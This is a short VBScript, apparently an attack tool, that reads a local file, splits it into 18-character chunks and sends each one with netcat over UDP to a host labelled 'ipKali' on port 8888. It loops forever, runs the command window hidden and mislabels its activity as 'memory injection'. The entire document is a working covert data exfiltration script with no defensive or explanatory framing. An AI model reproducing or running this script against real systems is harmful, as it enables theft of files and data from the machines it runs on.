Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objShell = CreateObject("WScript.Shell")

' Configuration
inputFile = "file.txt"
tempFile = "chunk.txt"
ipKali = "192.168.100.20"
port = "8888"

If Not objFSO.FileExists(inputFile) Then
    WScript.Echo "Error: File not found " & inputFile
    WScript.Quit
End If

Set objTextFile = objFSO.OpenTextFile(inputFile, 1)
strContent = objTextFile.ReadAll
objTextFile.Close

WScript.Echo "Starting memory injection."

Do
    For i = 1 To Len(strContent) Step 18
        chunk = Mid(strContent, i, 18)
        
        Set objTempFile = objFSO.CreateTextFile(tempFile, True)
        objTempFile.Write chunk
        objTempFile.Close
        
        command = "cmd.exe /c nc -u -w 1 " & ipKali & " " & port & " < " & tempFile
        objShell.Run command, 0, True
        
        WScript.Sleep 500
    Next
Loop
